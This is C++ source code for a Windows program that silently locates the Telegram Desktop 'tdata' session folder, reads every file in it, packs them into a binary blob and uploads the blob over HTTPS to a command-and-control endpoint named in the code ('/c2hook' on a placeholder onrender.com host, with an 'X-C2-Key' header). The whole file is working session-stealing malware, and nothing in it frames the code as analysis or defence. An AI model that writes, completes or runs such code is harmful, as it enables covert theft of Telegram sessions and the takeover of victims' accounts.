#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>
#include <filesystem>
#include <fstream>
#include <cstdint>

#pragma comment(lib, "winhttp.lib")

namespace fs = std::filesystem;

#ifndef C2_HOST
#define C2_HOST L"REPLACE.onrender.com"
#endif
#ifndef C2_KEY
#define C2_KEY L"REPLACE_KEY"
#endif

static const wchar_t* C2_PATH = L"/c2hook";
static const INTERNET_PORT C2_PORT = INTERNET_DEFAULT_HTTPS_PORT;

static std::string read_file(const fs::path& p) {
    std::ifstream f(p, std::ios::binary);
    if (!f) return {};
    return std::string((std::istreambuf_iterator<char>(f)),
                        std::istreambuf_iterator<char>());
}

static void put_u16(std::string& b, uint16_t v) {
    b.push_back((char)(v & 0xFF));
    b.push_back((char)((v >> 8) & 0xFF));
}
static void put_u32(std::string& b, uint32_t v) {
    b.push_back((char)(v & 0xFF));
    b.push_back((char)((v >> 8) & 0xFF));
    b.push_back((char)((v >> 16) & 0xFF));
    b.push_back((char)((v >> 24) & 0xFF));
}

static fs::path find_tdata() {
    try {
        std::error_code ec;
        wchar_t buf[MAX_PATH];
        DWORD n = GetEnvironmentVariableW(L"APPDATA", buf, MAX_PATH);
        if (!n) return {};
        fs::path p = fs::path(buf) / L"Telegram Desktop" / L"tdata";
        if (fs::exists(p, ec) && !ec && fs::is_directory(p, ec) && !ec) return p;
        ec.clear();
        n = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
        if (n) {
            fs::path p2 = fs::path(buf) / L"Telegram Desktop" / L"tdata";
            if (fs::exists(p2, ec) && !ec && fs::is_directory(p2, ec) && !ec) return p2;
        }
    } catch (...) {
    }
    return {};
}

static std::string build_blob(const fs::path& tdata) {
    try {
        std::vector<std::pair<std::string, std::string>> files;
        std::error_code ec;
        for (auto& e : fs::recursive_directory_iterator(tdata, ec)) {
            if (ec) break;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            auto rel = fs::relative(e.path(), tdata, ec);
            if (ec) { ec.clear(); continue; }
            std::string name = rel.u8string();
            std::string data = read_file(e.path());
            if (data.empty()) continue;
            files.emplace_back(name, std::move(data));
        }
        std::string blob;
        put_u32(blob, (uint32_t)files.size());
        for (auto& kv : files) {
            const std::string& name = kv.first;
            const std::string& data = kv.second;
            put_u16(blob, (uint16_t)name.size());
            blob.append(name);
            put_u32(blob, (uint32_t)data.size());
            blob.append(data);
        }
        return blob;
    } catch (...) {
        return {};
    }
}

static bool post_blob(const std::string& blob) {
    HINTERNET hSession = WinHttpOpen(L"", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, C2_HOST, C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", C2_PATH,
                                            nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    std::wstring hdr = L"X-C2-Key: ";
    hdr += C2_KEY;
    hdr += L"\r\nContent-Type: application/octet-stream\r\n";

    BOOL ok = WinHttpSendRequest(hRequest, hdr.c_str(), (DWORD)hdr.size(),
                                 (LPVOID)blob.data(), (DWORD)blob.size(),
                                 (DWORD)blob.size(), 0);
    if (ok) ok = WinHttpReceiveResponse(hRequest, nullptr);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return ok == TRUE;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    fs::path tdata = find_tdata();
    if (!tdata.empty()) {
        std::string blob = build_blob(tdata);
        if (!blob.empty()) post_blob(blob);
    }
    return 0;
}